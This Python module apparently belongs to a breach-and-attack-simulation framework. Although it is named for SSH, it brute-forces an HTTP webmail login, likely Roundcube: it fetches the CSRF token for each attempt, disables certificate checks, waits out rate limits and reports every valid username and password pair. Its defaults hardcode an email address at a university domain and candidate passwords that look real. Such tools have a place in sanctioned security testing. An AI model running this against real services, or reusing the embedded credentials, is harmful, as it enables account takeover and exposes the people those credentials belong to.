"""
Simple HTTP Credential Bruteforce Module
Tries every username + password combo and reports pass/fail
"""

import re
import logging
import requests
import urllib3

from typing import List
from bas_engine.attack_modules.base import BaseAttackModule
from bas_engine.models.simulation import Severity

urllib3.disable_warnings()

logger = logging.getLogger("secureforge.module.ssh_bruteforce")


DEFAULT_USERNAMES = ["user35@tlsoc.cse.iitb.ac.in"]
DEFAULT_PASSWORDS = ["user35", "Pixels@summersoc26"]


class SSHBruteForceModule(BaseAttackModule):

    MODULE_NAME   = "ssh_bruteforce"
    DESCRIPTION   = "Simple HTTP credential bruteforce simulation"
    MITRE_TACTIC  = "Credential Access"
    MITRE_IDS     = ["T1110", "T1110.001"]

    def _load_lines(self, path, default):
        try:
            with open(path) as f:
                lines = [l.strip() for l in f if l.strip()]
            return lines if lines else default
        except Exception:
            return default

    def _try_one(self, login_url, username, password, timeout):
        try:
            s = requests.Session()
            s.verify = False
            s.headers.update({"User-Agent": "Mozilla/5.0"})

            # Fresh GET to grab a fresh token
            r = s.get(login_url, timeout=timeout)

            m = re.search(r'name="_token"\s+value="([^"]+)"', r.text)
            token = m.group(1) if m else ''

            payload = {
                '_user':     username,
                '_pass':     password,
                '_token':    token,
                '_task':     'login',
                '_action':   'login',
                '_timezone': '_default_',
                '_url':      '',
            }

            r2 = s.post(
                login_url + '?_task=login',
                data=payload,
                timeout=timeout,
                allow_redirects=True
            )

            if '_task=mail' in r2.url:
                return "success"
            if r2.status_code == 429:
                return "rate_limited"
            return "auth_failed"

        except requests.exceptions.Timeout:
            return "timeout"
        except requests.exceptions.ConnectionError:
            return "refused"
        except Exception as e:
            logger.error(f"Auth error: {e}")
            return "other"

    async def execute(self) -> List:

        findings  = []
        successes = []
        total     = 0

        target = self.target
        if not target.startswith("http"):
            target = "https://" + target

        timeout = float(self.options.get("timeout", 10.0))

        usernames = self._load_lines(
            self.options.get("username_file", "bas_engine/attack_modules/wordlists/usernames.txt"),
            DEFAULT_USERNAMES
        )
        passwords = self._load_lines(
            self.options.get("password_file", "bas_engine/attack_modules/wordlists/passwords.txt"),
            DEFAULT_PASSWORDS
        )

        print(f"\n[BRUTEFORCE] Target: {target}")
        print(f"[BRUTEFORCE] {len(usernames)} usernames x {len(passwords)} passwords = {len(usernames)*len(passwords)} combos\n")

        for password in passwords:
            for username in usernames:
                total += 1
                result = self._try_one(target, username, password, timeout)

                if result == "success":
                    print(f"[SUCCESS] {username}:{password}  ✓")
                    successes.append((username, password))
                elif result == "auth_failed":
                    print(f"[FAIL]    {username}:{password}")
                elif result == "timeout":
                    print(f"[TIMEOUT] {username}:{password}")
                elif result == "rate_limited":
                    import time
                    print(f"[RATELIMIT] {username}:{password} — waiting 5s")
                    time.sleep(5)
                elif result == "refused":
                    print(f"[REFUSED] {username}:{password} — cannot reach target")
                else:
                    print(f"[OTHER]   {username}:{password}")

        print(f"\n[DONE] {total} attempts | {len(successes)} success(es)")

        if successes:
            findings.append(self.finding(
                title="HTTP Credential Compromise",
                description=f"{len(successes)} valid credential pair(s) found: {successes}",
                severity=Severity.CRITICAL,
                mitre_id="T1110.001",
                evidence=str(successes),
                remediation="Enable MFA, implement account lockout, deploy WAF rate limiting.",
            ))
        else:
            findings.append(self.finding(
                title="HTTP Credential Attack — No Success",
                description=f"{total} credential attempts, none succeeded.",
                severity=Severity.INFO,
            ))

        findings.append(self.finding(
            title="Bruteforce Telemetry",
            description="Credential attack simulation telemetry",
            severity=Severity.INFO,
            raw_data={
                "total_attempts": total,
                "successes": successes,
                "target": target,
            },
        ))

        return findings
